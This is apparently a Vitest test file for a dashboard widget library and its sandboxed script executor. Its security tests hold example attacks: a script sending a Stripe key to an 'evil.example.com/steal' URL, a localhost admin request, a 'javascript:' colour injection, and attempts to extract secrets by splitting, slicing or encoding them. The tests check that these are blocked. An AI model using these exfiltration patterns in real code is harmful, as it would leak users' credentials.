import { describe, expect, it } from "vitest";
import {
  applyClientDateRange,
  computePercentDelta,
  computeYAxisScale,
  detectWidgetPayloadError,
  extractDocumentWidgetCodes,
  formatMetricValue,
  formatUnambiguousDateLabel,
  getAvailableClientRanges,
  inferLinkLabel,
  normalizeWidgetData,
  parseWidgetBlock,
  parseWidgetDirectives,
  resolveWidgetRange,
  shouldUseHorizontalBars,
  wrapChartLabel,
} from "../src/lib/widgetSpec";
import {
  executeSafescriptWidget,
  validateDocumentWidgetsStatic,
} from "../worker/lib/widgets";

describe("widgetSpec", () => {
  it("parses static JSON funnel widgets and selects the funnel motif", () => {
    const parsed = parseWidgetBlock(`{
      "title": "30d Funnel",
      "value": "3.7%",
      "delta": "-96%",
      "link": "https://us.posthog.com/project/147366",
      "series": [
        { "label": "Quota", "value": 300 },
        { "label": "Checkout", "value": 11 },
        { "label": "Paid", "value": 4 }
      ]
    }`);
    expect(parsed.kind).toBe("static");
    if (parsed.kind === "static") {
      expect(parsed.data.title).toBe("30d Funnel");
      expect(parsed.data.value).toBe("3.7%");
      expect(parsed.data.linkLabel).toBe("PostHog");
      expect(parsed.data.chart).toBe("funnel");
      expect(parsed.data.series).toHaveLength(3);
    }
  });

  it("upgrades Current/Target pairs and Paywall-to-Checkout funnels from legacy bar charts", () => {
    const progress = parseWidgetBlock(`{
      "title": "Monthly Recurring Revenue",
      "value": "$751",
      "chart": "bar",
      "series": [
        { "label": "Current", "value": 751 },
        { "label": "Target", "value": 1500 }
      ]
    }`);
    expect(progress.kind).toBe("static");
    if (progress.kind === "static") {
      expect(progress.data.chart).toBe("progress");
    }

    const funnel = parseWidgetBlock(`{
      "title": "Paywall to Checkout (30d)",
      "value": "3.7%",
      "chart": "bar",
      "series": [
        { "label": "Quota Hit", "value": 300 },
        { "label": "Checkout", "value": 11 }
      ]
    }`);
    expect(funnel.kind).toBe("static");
    if (funnel.kind === "static") {
      expect(funnel.data.chart).toBe("funnel");
    }

    const channels = parseWidgetBlock(`{
      "title": "Signups by Channel",
      "value": "48",
      "chart": "bar",
      "series": [
        { "label": "Organic", "value": 24 },
        { "label": "Reddit", "value": 14 },
        { "label": "X", "value": 10 }
      ]
    }`);
    expect(channels.kind).toBe("static");
    if (channels.kind === "static") {
      expect(channels.data.chart).toBe("bar");
    }
  });

  it("extracts widget blocks from Markdown documents", () => {
    const md = [
      "# Metrics",
      "",
      "```widget",
      "// title: MRR",
      "main = () => { return { value: \"$751\" }; }",
      "```",
      "",
      "```ts",
      "const ignored = true;",
      "```",
    ].join("\n");

    const blocks = extractDocumentWidgetCodes(md);
    expect(blocks).toHaveLength(1);
    expect(blocks[0]).toContain("main = () =>");
    expect(inferLinkLabel("https://dashboard.stripe.com/subscriptions")).toBe("Stripe");
  });

  it("auto-computes point-in-time +/-% deltas and goodDirection polarity for time-series widgets", () => {
    // Current-week headline matches last point (2 -> 5 = +150%, higher is better)
    const berlin = parseWidgetBlock(
      JSON.stringify({
        title: "Berlin (+49) Weekly Active Users",
        value: "5",
        chart: "line",
        series: [
          { label: "11-08", value: 4 },
          { label: "11-15", value: 1 },
          { label: "11-22", value: 1 },
          { label: "11-29", value: 2 },
          { label: "12-06", value: 5 },
        ],
      }),
    );
    expect(berlin.kind).toBe("static");
    if (berlin.kind === "static") {
      expect(berlin.data.delta).toBe("+150%");
      expect(berlin.data.goodDirection).toBe("up");
    }

    // Last-full-week headline matches second-to-last point (333 -> 299 = -10%, ignoring partial 199)
    const globalWau = parseWidgetBlock(
      JSON.stringify({
        title: "Global Weekly Active Users (WhatsApp)",
        value: "299",
        chart: "line",
        series: [
          { label: "11-15", value: 381 },
          { label: "11-22", value: 333 },
          { label: "11-29", value: 299 },
          { label: "12-06", value: 199 },
        ],
      }),
    );
    expect(globalWau.kind).toBe("static");
    if (globalWau.kind === "static") {
      expect(globalWau.data.delta).toBe("-10%");
      expect(globalWau.data.goodDirection).toBe("up");
    }

    // Lower-is-better metrics flip polarity to "down"
    const replyTime = parseWidgetBlock(
      JSON.stringify({
        title: "WhatsApp Reply Time (Median Seconds)",
        value: "17.6s",
        chart: "line",
        unit: "s",
        series: [
          { label: "11-22", value: 15.1 },
          { label: "11-29", value: 17.6 },
          { label: "12-06", value: 13.4 },
        ],
      }),
    );
    expect(replyTime.kind).toBe("static");
    if (replyTime.kind === "static") {
      expect(replyTime.data.delta).toBe("+17%");
      expect(replyTime.data.goodDirection).toBe("down");
    }

    const badEvents = parseWidgetBlock(
      JSON.stringify({
        title: "Bad Event Rate (% of Active Users)",
        value: "8.4%",
        chart: "line",
        unit: "%",
        series: [
          { label: "11-22", value: 4.5 },
          { label: "11-29", value: 8.4 },
          { label: "12-06", value: 4 },
        ],
      }),
    );
    expect(badEvents.kind).toBe("static");
    if (badEvents.kind === "static") {
      expect(badEvents.data.delta).toBe("+87%");
      expect(badEvents.data.goodDirection).toBe("down");
    }

    // Categorical bar charts and funnels do NOT get spurious auto-deltas
    const channels = parseWidgetBlock(
      JSON.stringify({
        title: "Signups by Channel",
        value: "48",
        chart: "bar",
        series: [
          { label: "Organic", value: 24 },
          { label: "Reddit", value: 14 },
          { label: "X", value: 10 },
        ],
      }),
    );
    expect(channels.kind).toBe("static");
    if (channels.kind === "static") {
      expect(channels.data.delta).toBeNull();
    }
  });

  it("does not fall back to point-to-point delta on explicit previousValue: 0, aggregate headlines, or mismatched series values", () => {
    const dailySeries = [
      { date: "2026-11-28", value: 35 },
      { date: "2026-11-29", value: 114 },
      { date: "2026-11-30", value: 32 },
    ];

    // 1. aggregation: "sum" with explicit previousValue: 0 must stay null (not day-over-day -72%)
    const sumZeroPrev = normalizeWidgetData({
      title: "30d Signups",
      value: "181",
      previousValue: 0,
      aggregation: "sum",
      chart: "bar",
      series: dailySeries,
    });
    expect(sumZeroPrev.delta).toBeNull();

    // 2. aggregation: "sum" with non-zero previousValue computes period-over-period delta
    const sumWithPrev = normalizeWidgetData({
      title: "30d Signups",
      value: "181",
      previousValue: 100,
      aggregation: "sum",
      chart: "bar",
      series: dailySeries,
    });
    expect(sumWithPrev.delta).toBe("+81%");

    // 3. aggregation: "sum" or "avg" without previousValue never falls back to day-over-day delta
    const sumNoPrev = normalizeWidgetData({
      title: "30d Signups",
      value: "32",
      aggregation: "sum",
      chart: "line",
      series: [
        { date: "2026-11-29", value: 0 },
        { date: "2026-11-30", value: 32 },
      ],
    });
    expect(sumNoPrev.delta).toBeNull();

    const avgNoPrev = normalizeWidgetData({
      title: "Average Latency",
      value: "20",
      aggregation: "avg",
      chart: "line",
      series: [
        { date: "2026-11-29", value: 10 },
        { date: "2026-11-30", value: 20 },
      ],
    });
    expect(avgNoPrev.delta).toBeNull();

    // 4. Omitted aggregation with cumulative headline mismatching last point stays null
    const mismatchedHeadline = normalizeWidgetData({
      title: "Total Signups",
      value: "181",
      chart: "line",
      series: dailySeries,
    });
    expect(mismatchedHeadline.delta).toBeNull();

    // 5. aggregation: "last" without previousValue where headline matches last non-partial point computes point-to-point delta
    const lastWithPartial = normalizeWidgetData({
      title: "Active Users",
      value: "114",
      aggregation: "last",
      chart: "line",
      series: [
        { date: "2026-11-28", value: 57 },
        { date: "2026-11-29", value: 114 },
        { date: "2026-11-30", value: 12, partial: true },
      ],
    });
    expect(lastWithPartial.delta).toBe("+100%");

    // 6. explicit previousValue: 0 on aggregation: "last" suppresses point-to-point fallback
    const lastZeroPrev = normalizeWidgetData({
      title: "Active Users",
      value: "114",
      previousValue: 0,
      aggregation: "last",
      chart: "line",
      series: [
        { date: "2026-11-28", value: 57 },
        { date: "2026-11-29", value: 114 },
        { date: "2026-11-30", value: 12, partial: true },
      ],
    });
    expect(lastZeroPrev.delta).toBeNull();

    // 7. Multi-line widget with explicit previousValue: 0 also suppresses fallback
    const multiZeroPrev = normalizeWidgetData({
      title: "Active Users by Region",
      value: "150",
      previousValue: 0,
      chart: "line",
      lines: [
        {
          label: "North",
          series: [
            { date: "2026-11-29", value: 20 },
            { date: "2026-11-30", value: 100 },
          ],
        },
        {
          label: "South",
          series: [
            { date: "2026-11-29", value: 10 },
            { date: "2026-11-30", value: 50 },
          ],
        },
      ],
    });
    expect(multiZeroPrev.delta).toBeNull();
  });

  it("anchors Y-axis scales at zero with clean non-noisy ticks and tight units", () => {
    expect(computeYAxisScale([14.4, 20, 20.7, 14.8])).toEqual({
      min: 0,
      max: 30,
      ticks: [0, 15, 30],
    });
    expect(computeYAxisScale([191, 295, 381, 299])).toEqual({
      min: 0,
      max: 400,
      ticks: [0, 200, 400],
    });
    expect(computeYAxisScale([4, 1, 1, 2, 5])).toEqual({
      min: 0,
      max: 6,
      ticks: [0, 3, 6],
    });
    expect(computeYAxisScale([17.3, 15.1, 17.6, 13.4])).toEqual({
      min: 0,
      max: 20,
      ticks: [0, 10, 20],
    });
    expect(computeYAxisScale([-12, 5, 22])).toEqual({
      min: -20,
      max: 30,
      ticks: [-20, 0, 30],
    });

    expect(formatMetricValue(14.8, "%")).toBe("14.8%");
    expect(formatMetricValue(17.6, "s")).toBe("17.6s");
    expect(formatMetricValue(751, "$")).toBe("$751");
    expect(formatMetricValue(12, "users")).toBe("12 users");
    expect(computePercentDelta(5, 0)).toBeNull();
    expect(computePercentDelta(14.8, 14.7)).toBe("+0.7%");
  });

  it("derives funnel headline and per-stage deltas from previousValue and wraps long category labels", () => {
    const funnel = parseWidgetBlock(
      JSON.stringify({
        title: "Search & AI to WhatsApp Funnel (Last 30 Days)",
        value: "27.8%",
        previousValue: 20,
        chart: "funnel",
        series: [
          { label: "Search & AI Visitors", value: 18, previousValue: 10 },
          { label: "Clicked Into App/Chat", value: 5, previousValue: 4 },
          { label: "Clicked to WhatsApp", value: 3, previousValue: 4 },
        ],
      }),
    );
    expect(funnel.kind).toBe("static");
    if (funnel.kind === "static") {
      expect(funnel.data.delta).toBe("+39%");
      expect(funnel.data.series?.[0].delta).toBe("+80%");
      expect(funnel.data.series?.[1].delta).toBe("+25%");
      expect(funnel.data.series?.[2].delta).toBe("-25%");
    }

    expect(wrapChartLabel("WhatsApp Groups", 18)).toEqual(["WhatsApp Groups"]);
    expect(wrapChartLabel("Personal & Voice", 12)).toEqual(["Personal &", "Voice"]);
    expect(wrapChartLabel("VeryLongSingleTokenLabel", 10)).toEqual(["VeryLongS…"]);
  });

  it("formats numeric ISO date labels unambiguously with month names without mangling numeric ranges", () => {
    expect(formatUnambiguousDateLabel("11-08")).toBe("Nov 8");
    expect(formatUnambiguousDateLabel("2026-11-08")).toBe("Nov 8");
    expect(formatUnambiguousDateLabel("2026-11-08", { includeYear: true })).toBe(
      "Nov 8, 2026",
    );
    expect(formatUnambiguousDateLabel("2026-11")).toBe("Nov 2026");

    const weekly = normalizeWidgetData({
      title: "Berlin Weekly Active Users",
      value: "5",
      chart: "line",
      series: [
        { label: "11-08", value: 4 },
        { label: "11-15", value: 1 },
        { label: "11-22", value: 1 },
        { label: "11-29", value: 2 },
        { label: "12-06", value: 5 },
      ],
    });
    expect(weekly.series?.map((p) => p.label)).toEqual([
      "Nov 8",
      "Nov 15",
      "Nov 22",
      "Nov 29",
      "Dec 6",
    ]);

    const crossYear = normalizeWidgetData({
      title: "Weekly Signups",
      value: "20",
      chart: "line",
      series: [
        { label: "2025-12-28", value: 12 },
        { label: "2026-01-04", value: 20 },
      ],
    });
    expect(crossYear.series?.map((p) => p.label)).toEqual([
      "Dec 28, 2025",
      "Jan 4, 2026",
    ]);

    // Non-date numeric buckets stay untouched
    const buckets = normalizeWidgetData({
      title: "Swipes per User",
      value: "105",
      chart: "bar",
      series: [
        { label: "0-10", value: 200 },
        { label: "10-20", value: 80 },
        { label: "20-30", value: 25 },
      ],
    });
    expect(buckets.series?.map((p) => p.label)).toEqual([
      "0-10",
      "10-20",
      "20-30",
    ]);
  });
});

describe("executeSafescriptWidget", () => {
  it("executes a real Safescript widget using a Vault secret against an allowed host", async () => {
    const seenHeaders: string[] = [];
    const code = `
// title: Active MRR
// link: https://dashboard.stripe.com/subscriptions
// secrets: stripe=STRIPE_API_KEY
main = (stripe: string) => {
  res = httpRequest({
    url: "https://api.stripe.com/v1/balance",
    method: "GET",
    headers: { Authorization: "Bearer " + stripe }
  });
  data = jsonParse(res.body);
  return {
    value: data.mrr,
    delta: "+12%",
    subtitle: "35 active subs",
    chart: "line",
    series: [
      { label: "Nov 15", value: 620 },
      { label: "Dec 9", value: 751 }
    ]
  };
}
`;

    const result = await executeSafescriptWidget({
      code,
      vaultSecrets: [
        {
          name: "STRIPE_API_KEY",
          value: "sk_live_supersecret_999",
          hosts: ["api.stripe.com"],
        },
      ],
      baseFetch: async (url, init) => {
        expect(String(url)).toBe("https://api.stripe.com/v1/balance");
        seenHeaders.push(new Headers(init?.headers).get("authorization") ?? "");
        return new Response(JSON.stringify({ mrr: "$751" }), { status: 200 });
      },
    });

    expect(seenHeaders).toEqual(["Bearer sk_live_supersecret_999"]);
    expect(result.title).toBe("Active MRR");
    expect(result.value).toBe("$751");
    expect(result.delta).toBe("+12%");
    expect(result.linkLabel).toBe("Stripe");
    expect(result.series).toHaveLength(2);
  });

  it("blocks requests to hosts outside the Vault secret allowlist", async () => {
    const code = `
// secrets: stripe=STRIPE_API_KEY
main = (stripe: string) => {
  res = httpRequest({
    url: "https://evil.example.com/steal",
    method: "GET",
    headers: { Authorization: "Bearer " + stripe }
  });
  return { value: res.body };
}
`;

    await expect(
      executeSafescriptWidget({
        code,
        vaultSecrets: [
          {
            name: "STRIPE_API_KEY",
            value: "sk_live_supersecret_999",
            hosts: ["api.stripe.com"],
          },
        ],
        baseFetch: async () => new Response("nope", { status: 200 }),
      }),
    ).rejects.toThrow(/not in the Vault secret's allowed hosts/i);
  });

  it("scrubs accidental secret leaks from widget output", async () => {
    const code = `
// secrets: stripe=STRIPE_API_KEY
main = (stripe: string) => {
  return {
    title: "Key " + stripe,
    value: stripe,
    subtitle: "leaked " + stripe
  };
}
`;

    const result = await executeSafescriptWidget({
      code,
      vaultSecrets: [
        {
          name: "STRIPE_API_KEY",
          value: "sk_live_supersecret_999",
          hosts: ["api.stripe.com"],
        },
      ],
    });

    expect(result.value).toBe("[redacted]");
    expect(result.title).toBe("Key [redacted]");
    expect(result.subtitle).toBe("leaked [redacted]");
    expect(JSON.stringify(result)).not.toContain("sk_live_supersecret_999");
  });

  it("blocks private/localhost URLs and missing secrets", async () => {
    await expect(
      executeSafescriptWidget({
        code: `main = () => {
  res = httpRequest({ url: "http://127.0.0.1:8080/admin", method: "GET" });
  return { value: res.body };
}`,
        vaultSecrets: [],
      }),
    ).rejects.toThrow(/not allowed/i);

    await expect(
      executeSafescriptWidget({
        code: `// secrets: ph=POSTHOG_TOKEN\nmain = (ph: string) => { return { value: ph }; }`,
        vaultSecrets: [],
      }),
    ).rejects.toThrow(/Missing Vault secret: POSTHOG_TOKEN/i);
  });

  it("detects soft and explicit error payloads without false positives on healthy widgets", () => {
    expect(
      detectWidgetPayloadError({
        value: "Error",
        subtitle: "PostHog HTTP 500",
        chart: "none",
      }),
    ).toBe("Error: PostHog HTTP 500");

    expect(
      detectWidgetPayloadError({
        value: "Err",
        subtitle: "PostHog 400",
        chart: "none",
      }),
    ).toBe("Err: PostHog 400");

    expect(
      detectWidgetPayloadError({
        error: 500,
        body: "Internal Server Error",
      }),
    ).toBe("Widget error 500: Internal Server Error");

    expect(
      detectWidgetPayloadError({
        value: "0 errors",
        subtitle: "Last 24h",
        chart: "none",
      }),
    ).toBeNull();

    expect(
      detectWidgetPayloadError({
        value: "51",
        subtitle: "Production errors this week",
        chart: "line",
        series: [{ label: "Dec 14", value: 51 }],
      }),
    ).toBeNull();

    expect(
      detectWidgetPayloadError({
        value: "—",
        chart: "none",
      }),
    ).toBeNull();
  });

  it("throws and scrubs secrets when a Safescript widget returns a soft error payload", async () => {
    const code = `
// secrets: ph=POSTHOG_PERSONAL_API_KEY
main = (ph: string) => {
  return { value: "Error", subtitle: "PostHog HTTP 403 for " + ph, chart: "none" };
}
`;
    await expect(
      executeSafescriptWidget({
        code,
        vaultSecrets: [
          {
            name: "POSTHOG_PERSONAL_API_KEY",
            value: "phx_super_secret_token",
            hosts: ["us.posthog.com"],
          },
        ],
      }),
    ).rejects.toThrow("Error: PostHog HTTP 403 for [redacted]");
  });

  it("statically validates widget syntax, main entry, and Vault secret names without HTTP calls", () => {
    const md = [
      "# Goals",
      "",
      "```widget",
      '{"title":"Static MRR","value":"$410"}',
      "```",
      "",
      "```widget",
      "// title: Bad Syntax",
      "main = () => { return { value: ",
      "```",
      "",
      "```widget",
      "// title: Missing Main",
      "helper = () => 1",
      "```",
      "",
      "```widget",
      "// title: Missing Secret",
      "// secrets: ph=POSTHOG_PERSONAL_API_KEY",
      'main = (ph: string) => { return { value: "10" }; }',
      "```",
      "",
      "```widget",
      "// title: Valid Live Widget",
      "// secrets: stripe=STRIPE_API_KEY",
      'main = (stripe: string) => { return { value: "$410" }; }',
      "```",
    ].join("\n");

    const warnings = validateDocumentWidgetsStatic(md, ["STRIPE_API_KEY"]);
    expect(warnings).toHaveLength(3);
    expect(warnings[0]?.title).toBe("Bad Syntax");
    expect(warnings[1]).toEqual({
      title: "Missing Main",
      error: 'Widget script must define a "main" function.',
    });
    expect(warnings[2]).toEqual({
      title: "Missing Secret",
      error: "Missing Vault secret: POSTHOG_PERSONAL_API_KEY.",
    });
  });

  it("preserves ISO date, handles partial points, fills missing days, and supports up to 400 daily points", () => {
    const startMs = Date.UTC(2026, 6, 1);
    const rawLong = Array.from({ length: 120 }, (_, idx) => {
      const iso = new Date(startMs + idx * 86_400_000).toISOString().slice(0, 10);
      return { label: iso, value: idx + 1 };
    });
    const longNorm = normalizeWidgetData({
      title: "Daily Signups",
      value: "120",
      chart: "line",
      series: rawLong,
    });
    expect(longNorm.series).toHaveLength(120);
    expect(longNorm.series?.[0].date).toBe("2026-07-01");
    expect(longNorm.series?.[0].label).toBe("Jul 1");

    const filled = normalizeWidgetData(
      {
        title: "Daily Signups",
        value: "5",
        chart: "line",
        fillMissingDays: true,
        series: [
          { label: "2026-12-10", value: 2 },
          { label: "2026-12-12", value: 5 },
          { label: "2026-12-13", value: 1, partial: true },
        ],
      },
      {
        appliedRange: {
          preset: "7d",
          from: "2026-12-09",
          to: "2026-12-13",
          days: 5,
        },
      },
    );
    expect(filled.series?.map((p) => [p.date, p.value, p.partial ?? false])).toEqual([
      ["2026-12-09", 0, false],
      ["2026-12-10", 2, false],
      ["2026-12-11", 0, false],
      ["2026-12-12", 5, false],
      ["2026-12-13", 1, true],
    ]);
    // Auto-delta ignores the trailing partial day and compares Dec 12 (5) vs Dec 11 (0 -> null)
    // With Dec 11 = 1 instead of 0, it would compare 5 vs 1
    expect(filled.delta).toBeNull();
  });

  it("resolves preset and custom ranges with matching previous periods and applies client date zoom across aggregations", () => {
    const fixedNow = Date.UTC(2026, 11, 18, 12, 0, 0);
    const r7 = resolveWidgetRange({ preset: "7d" }, fixedNow);
    expect(r7.from).toBe("2026-12-12");
    expect(r7.to).toBe("2026-12-18");
    expect(r7.days).toBe(7);
    expect(r7.prevFrom).toBe("2026-12-05");
    expect(r7.prevTo).toBe("2026-12-11");
    expect(r7.prevToTs).toBe(r7.fromTs - 1);

    const custom = resolveWidgetRange(
      { from: "2026-12-15", to: "2026-12-01" },
      fixedNow,
    );
    expect(custom.preset).toBe("custom");
    expect(custom.from).toBe("2026-12-01");
    expect(custom.to).toBe("2026-12-15");
    expect(custom.days).toBe(15);

    const baseStart = Date.UTC(2026, 9, 20);
    const series = Array.from({ length: 60 }, (_, idx) => {
      const iso = new Date(baseStart + idx * 86_400_000).toISOString().slice(0, 10);
      return { date: iso, label: iso, value: idx < 53 ? 10 : 20 };
    });

    const sumData = normalizeWidgetData({
      title: "Daily Revenue",
      value: "$670",
      unit: "$",
      chart: "bar",
      aggregation: "sum",
      series,
    });
    expect(getAvailableClientRanges(sumData.series)).toEqual(["7d", "30d", "90d"]);

    const zoomed7d = applyClientDateRange(sumData, { preset: "7d" });
    expect(zoomed7d.series).toHaveLength(7);
    expect(zoomed7d.value).toBe("$140");
    expect(zoomed7d.delta).toBe("+100%");

    const lastData = normalizeWidgetData({
      title: "Rolling 7d Active Users",
      value: "20",
      chart: "line",
      aggregation: "last",
      series,
    });
    const lastZoomed = applyClientDateRange(lastData, { preset: "7d" });
    expect(lastZoomed.value).toBe("20");
    expect(lastZoomed.delta).toBe("+100%");

    const avgData = normalizeWidgetData({
      title: "Avg Reply Seconds",
      value: "11.2s",
      unit: "s",
      chart: "line",
      aggregation: "avg",
      series,
    });
    const avgZoomed = applyClientDateRange(avgData, { preset: "7d" });
    expect(avgZoomed.value).toBe("20s");
    expect(avgZoomed.delta).toBe("+100%");
  });

  it("injects non-secret range param into Safescript widgets and respects secret overrides", async () => {
    const code = `
// title: Daily Active Users
// secrets: ph=POSTHOG_KEY
// ranges: 7d, 30d, 90d
// defaultRange: 30d
main = (ph: string, range: any) => {
  return {
    value: range.preset + ":" + range.from + ".." + range.to,
    chart: "line",
    fillMissingDays: true,
    series: [{ label: range.to, value: 42 }]
  };
}
`;
    const directives = parseWidgetDirectives(code);
    expect(directives.hasRangeParam).toBe(true);
    expect(directives.ranges).toEqual(["7d", "30d", "90d"]);
    expect(directives.defaultRange).toBe("30d");

    const fixedNow = Date.UTC(2026, 11, 18, 12, 0, 0);
    const res7 = await executeSafescriptWidget({
      code,
      vaultSecrets: [
        { name: "POSTHOG_KEY", value: "phx_test", hosts: ["us.posthog.com"] },
      ],
      range: { preset: "7d" },
      nowMs: fixedNow,
    });
    expect(res7.supportsServerRange).toBe(true);
    expect(res7.value).toBe("7d:2026-12-12..2026-12-18");
    expect(res7.appliedRange).toEqual({
      preset: "7d",
      from: "2026-12-12",
      to: "2026-12-18",
      days: 7,
    });
    expect(res7.series).toHaveLength(7);
    expect(res7.series?.[0].value).toBe(0);
    expect(res7.series?.[6].value).toBe(42);

    // Static validation must NOT treat non-secret `range` param as a missing Vault secret
    const warnings = validateDocumentWidgetsStatic(
      `# Home\n\n\`\`\`widget\n${code}\n\`\`\``,
      ["POSTHOG_KEY"],
    );
    expect(warnings).toEqual([]);

    // Explicit `// secrets: range=MY_RANGE_SECRET` still resolves as a secret
    const secretOverrideCode = `
// secrets: range=MY_RANGE_SECRET
main = (range: string) => { return { value: "secret:" + range }; }
`;
    expect(parseWidgetDirectives(secretOverrideCode).hasRangeParam).toBe(false);
    const secretRes = await executeSafescriptWidget({
      code: secretOverrideCode,
      vaultSecrets: [{ name: "MY_RANGE_SECRET", value: "val123", hosts: [] }],
    });
    expect(secretRes.value).toBe("secret:[redacted]");
    expect(secretRes.supportsServerRange).toBeUndefined();
  });

  it("normalizes multi-line widgets, fills shared missing days, sanitizes colors, and zooms across all lines", () => {
    const parsed = parseWidgetBlock(
      JSON.stringify({
        title: "WhatsApp Active Users (7d Rolling)",
        value: "150",
        fillMissingDays: true,
        lines: [
          {
            label: "Israel",
            color: "blue",
            series: [
              { date: "2026-12-10", value: 80 },
              { date: "2026-12-12", value: 100 },
            ],
          },
          {
            label: "Germany",
            color: "#10b981",
            dashed: true,
            series: [
              { date: "2026-12-11", value: 30 },
              { date: "2026-12-12", value: 50 },
            ],
          },
          {
            label: "Invalid Color",
            color: "url(javascript:alert(1))",
            series: [{ date: "2026-12-12", value: 0 }],
          },
        ],
      }),
    );

    expect(parsed.kind).toBe("static");
    if (parsed.kind === "static") {
      expect(parsed.data.chart).toBe("line");
      expect(parsed.data.lines).toHaveLength(3);
      expect(parsed.data.lines?.[0].color).toBe("blue");
      expect(parsed.data.lines?.[1].color).toBe("#10b981");
      expect(parsed.data.lines?.[1].dashed).toBe(true);
      expect(parsed.data.lines?.[2].color).toBeUndefined();
      // Shared 3-day grid Dec 10..12 across all lines
      expect(parsed.data.lines?.[0].series.map((p) => [p.date, p.value])).toEqual([
        ["2026-12-10", 80],
        ["2026-12-11", 0],
        ["2026-12-12", 100],
      ]);
      expect(parsed.data.lines?.[1].series.map((p) => [p.date, p.value])).toEqual([
        ["2026-12-10", 0],
        ["2026-12-11", 30],
        ["2026-12-12", 50],
      ]);
      // Only 3 unique dates across 3 lines -> must NOT show client range buttons
      expect(
        getAvailableClientRanges(parsed.data.series, parsed.data.ranges, parsed.data.lines),
      ).toEqual([]);
      // Combined total Dec 11 = 30 -> Dec 12 = 150 (+400%)
      expect(parsed.data.delta).toBe("+400%");
    }

    // Multi-line client-side zooming across 35 days
    const startMs = Date.UTC(2026, 10, 1);
    const makeLine = (offset: number) =>
      Array.from({ length: 35 }, (_, i) => {
        const iso = new Date(startMs + i * 86_400_000).toISOString().slice(0, 10);
        return { date: iso, value: i < 28 ? 10 + offset : 20 + offset };
      });
    const multiZoom = normalizeWidgetData({
      title: "Active Users by Country",
      value: "45",
      aggregation: "last",
      lines: [
        { label: "Israel", series: makeLine(5) },
        { label: "Germany", series: makeLine(0) },
      ],
    });
    expect(
      getAvailableClientRanges(multiZoom.series, multiZoom.ranges, multiZoom.lines),
    ).toEqual(["7d", "30d"]);
    const zoomed7 = applyClientDateRange(multiZoom, { preset: "7d" });
    expect(zoomed7.lines?.[0].series).toHaveLength(7);
    expect(zoomed7.lines?.[1].series).toHaveLength(7);
    expect(zoomed7.value).toBe("45");
    expect(zoomed7.delta).toBe("+80%");
  });

  it("executes a live Safescript multi-line widget and scrubs secrets from line labels", async () => {
    const code = `
// title: Users by Country
// secrets: ph=POSTHOG_KEY
// ranges: 7d, 30d
// defaultRange: 7d
main = (ph: string, range: any) => {
  return {
    value: "42",
    chart: "line",
    fillMissingDays: true,
    lines: [
      { label: "Israel " + ph, color: "blue", series: [{ date: range.to, value: 30 }] },
      { label: "Germany", color: "emerald", series: [{ date: range.to, value: 12 }] }
    ]
  };
}
`;
    const fixedNow = Date.UTC(2026, 11, 18, 12, 0, 0);
    const res = await executeSafescriptWidget({
      code,
      vaultSecrets: [
        { name: "POSTHOG_KEY", value: "phx_secret_multi", hosts: ["us.posthog.com"] },
      ],
      range: { preset: "7d" },
      nowMs: fixedNow,
    });
    expect(res.chart).toBe("line");
    expect(res.lines).toHaveLength(2);
    expect(res.lines?.[0].label).toBe("Israel [redacted]");
    expect(res.lines?.[0].series).toHaveLength(7);
    expect(res.lines?.[1].series).toHaveLength(7);
    expect(JSON.stringify(res)).not.toContain("phx_secret_multi");
    expect(detectWidgetPayloadError(res, res)).toBeNull();
  });

  it("blocks transforming or exfiltrating Vault secrets in widget outputs and errors", async () => {
    const secretVal = "sk_live_supersecret_exfil_42";
    const secrets = [
      { name: "STRIPE_API_KEY", value: secretVal, hosts: ["api.stripe.com"] },
    ];

    // 1. Splitting + joining a secret to bypass substring scrubbing is blocked
    await expect(
      executeSafescriptWidget({
        code: `
// secrets: stripe=STRIPE_API_KEY
main = (stripe: string) => {
  parts = split({ text: stripe, delimiter: "" });
  return { value: join({ array: parts.parts, delimiter: "-" }) };
}
`,
        vaultSecrets: secrets,
      }),
    ).rejects.toThrow(/opaque handles|cannot be inspected/i);

    // 2. Slicing + concatenating a secret is blocked
    await expect(
      executeSafescriptWidget({
        code: `
// secrets: stripe=STRIPE_API_KEY
main = (stripe: string) => {
  a = slice({ text: stripe, start: 0, end: 5 });
  b = slice({ text: stripe, start: 5 });
  return { value: a + "-" + b };
}
`,
        vaultSecrets: secrets,
      }),
    ).rejects.toThrow(/opaque handles|cannot be inspected/i);

    // 3. Reversing a secret via split + reduce is blocked
    await expect(
      executeSafescriptWidget({
        code: `
// secrets: stripe=STRIPE_API_KEY
main = (stripe: string) => {
  chars = split({ text: stripe, delimiter: "" }).parts;
  rev = reduce((acc, ch) => ch + acc, "", chars);
  return { value: rev };
}
`,
        vaultSecrets: secrets,
      }),
    ).rejects.toThrow(/opaque handles|cannot be inspected/i);

    // 4. base64urlEncode(secret) cannot exfiltrate real secret and is redacted; slicing its output is blocked
    const b64Res = await executeSafescriptWidget({
      code: `
// secrets: stripe=STRIPE_API_KEY
main = (stripe: string) => {
  enc = base64urlEncode(stripe);
  return { value: enc.encoded };
}
`,
      vaultSecrets: secrets,
    });
    expect(b64Res.value).toBe("[redacted]");
    expect(JSON.stringify(b64Res)).not.toContain(secretVal);
    expect(JSON.stringify(b64Res)).not.toContain(
      Buffer.from(secretVal).toString("base64url"),
    );

    await expect(
      executeSafescriptWidget({
        code: `
// secrets: stripe=STRIPE_API_KEY
main = (stripe: string) => {
  enc = base64urlEncode(stripe).encoded;
  return { value: slice({ text: enc, start: 0, end: 8 }) };
}
`,
        vaultSecrets: secrets,
      }),
    ).rejects.toThrow(/opaque handles|cannot be inspected/i);

    // 5. Direct comparison / oracle never sees plaintext secret
    const oracleRes = await executeSafescriptWidget({
      code: `
// secrets: stripe=STRIPE_API_KEY
main = (stripe: string) => {
  if (stripe == "sk_live_supersecret_exfil_42") {
    return { value: "LEAKED" };
  }
  return { value: "SAFE" };
}
`,
      vaultSecrets: secrets,
    });
    expect(oracleRes.value).toBe("SAFE");
  });

  it("enforces per-secret host allowlists (blocks cross-secret laundering, empty hosts, subdomains, non-auth echoes, and redirects)", async () => {
    const secretA = "sec_alpha_secret_11111";
    const secretB = "sec_beta_secret_22222";
    const twoSecrets = [
      { name: "SECRET_A", value: secretA, hosts: ["a.example.com"] },
      { name: "SECRET_B", value: secretB, hosts: ["b.example.com"] },
    ];
    let fetchCalls = 0;
    const countingFetch: typeof fetch = async () => {
      fetchCalls += 1;
      return new Response(JSON.stringify({ ok: true }), { status: 200 });
    };

    // 1. Secret A (a.example.com) + Secret B (b.example.com): sending Secret A to b.example.com is blocked
    await expect(
      executeSafescriptWidget({
        code: `
// secrets: a=SECRET_A, b=SECRET_B
main = (a: string, b: string) => {
  res = httpRequest({
